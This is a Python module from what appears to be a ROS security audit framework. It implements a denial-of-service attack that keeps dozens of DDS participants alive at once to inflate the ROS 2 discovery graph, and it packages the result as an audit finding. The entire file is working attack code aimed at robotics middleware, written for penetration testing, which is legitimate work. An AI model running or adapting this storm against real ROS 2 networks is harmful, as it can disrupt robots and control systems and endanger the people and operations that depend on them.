"""
ros2_discovery_storm: DDS discovery DoS — unlike ros2_dos
(sequential churn create→destroy, one participant at a time), this module
keeps dozens of DDS participants ALIVE simultaneously
throughout the attack window, inflating the discovery graph size
that every legitimate node must maintain and match against.

Implementation note: `rclpy.init()`/`create_node()` are NOT thread-safe
across concurrent threads (risks a process segfault if called
from N parallel threads) — therefore this module does NOT use multithreading.
The "storm" comes from the number of simultaneously live participants, not
from parallel creation.
"""
from __future__ import annotations

import os
import random
import time

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams

STORM_MAX_PARTICIPANTS = 50
_CREATE_INTERVAL = 0.05  # creation rate — leave time for each SPDP packet to propagate


class ROS2DiscoveryStormModule(AttackModule):
    MODULE_NAME = "ros2_discovery_storm"
    ROS_VERSION = "2"
    PHASE = "post"
    DEFAULT_DURATION = 20
    DESCRIPTION = (
        f"Discovery DoS: maintain up to {STORM_MAX_PARTICIPANTS} DDS participants "
        "alive simultaneously throughout the attack window, inflating the discovery graph "
        "that legitimate nodes must maintain."
    )
    REQUIRED_PARAMS: list[str] = []
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        pass

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rclpy

        domain_id = int(params.ros_domain_id)
        os.environ["ROS_DOMAIN_ID"] = str(domain_id)

        self.log.info(
            f"Starting discovery storm — domain_id={domain_id}, up to "
            f"{STORM_MAX_PARTICIPANTS} simultaneous participants, duration={params.duration_seconds}s"
        )

        rclpy.init(args=None)
        nodes: list = []
        errors = 0
        start = time.time()
        end_time = start + params.duration_seconds

        try:
            # Phase 1: grow the number of live participants to the cap or until
            # one third of the window is used (the rest is spent KEEPING THEM
            # alive, which is where the graph inflation effect comes from).
            grow_deadline = min(end_time, start + params.duration_seconds / 3)
            last_pct = -5
            while time.time() < grow_deadline and len(nodes) < STORM_MAX_PARTICIPANTS:
                try:
                    node_name = f"rosario_storm_{len(nodes)}_{random.randint(0, 0xFFFF):04x}"
                    nodes.append(rclpy.create_node(node_name))
                except Exception:
                    errors += 1
                elapsed = time.time() - start
                pct = int(100 * elapsed / max(params.duration_seconds, 1))
                if pct - last_pct >= 5:
                    self.log.progress(elapsed / params.duration_seconds, f"storm · {len(nodes)} live participants")
                    last_pct = pct
                time.sleep(_CREATE_INTERVAL)

            self.log.warning(
                f"{len(nodes)} simultaneous active DDS participants — keeping "
                f"alive for the rest of the window"
            )

            # Phase 2: keep them alive until the end — the inflated graph continues
            # forcing matching work on legitimate nodes for the duration.
            while time.time() < end_time:
                time.sleep(min(1.0, end_time - time.time()))
                elapsed = time.time() - start
                pct = int(100 * elapsed / max(params.duration_seconds, 1))
                if pct - last_pct >= 5:
                    self.log.progress(elapsed / params.duration_seconds, f"storm · {len(nodes)} live participants")
                    last_pct = pct
            self.log.progress(1.0, "complete")
        finally:
            for node in nodes:
                try:
                    node.destroy_node()
                except Exception:
                    pass
            try:
                rclpy.shutdown()
            except Exception:
                pass

        elapsed = time.time() - start

        self.log.success(
            f"Discovery storm complete: {len(nodes)} simultaneous participants "
            f"for {elapsed:.1f}s, {errors} creation errors"
        )

        # Effect accuracy (same criteria as ros2_dos): the module GENERATES real
        # discovery load, but does not measure degradation on the target.
        ran = len(nodes) > 0
        severity = Severity.HIGH if ran else Severity.INFO
        findings = [
            Finding(
                title=("DDS discovery graph inflated (target impact not measured)"
                       if ran else "Discovery storm had no effect"),
                description=(
                    f"Kept {len(nodes)} DDS participants alive simultaneously in "
                    f"domain_id={domain_id} for {elapsed:.1f}s, inflating the discovery graph "
                    f"that every legitimate node must maintain and match against. Degradation "
                    f"is not measured by this module."
                    if ran else
                    f"No DDS participants were created ({errors} errors): the storm did not run."
                ),
                evidence=f"Simultaneous participants: {len(nodes)} | Duration: {elapsed:.1f}s | Errors: {errors}",
                severity=severity,
                confidence="potential",
            )
        ]

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=f"Discovery storm: {len(nodes)} simultaneous DDS participants for {elapsed:.1f}s",
            findings=findings,
            success=ran,
        )
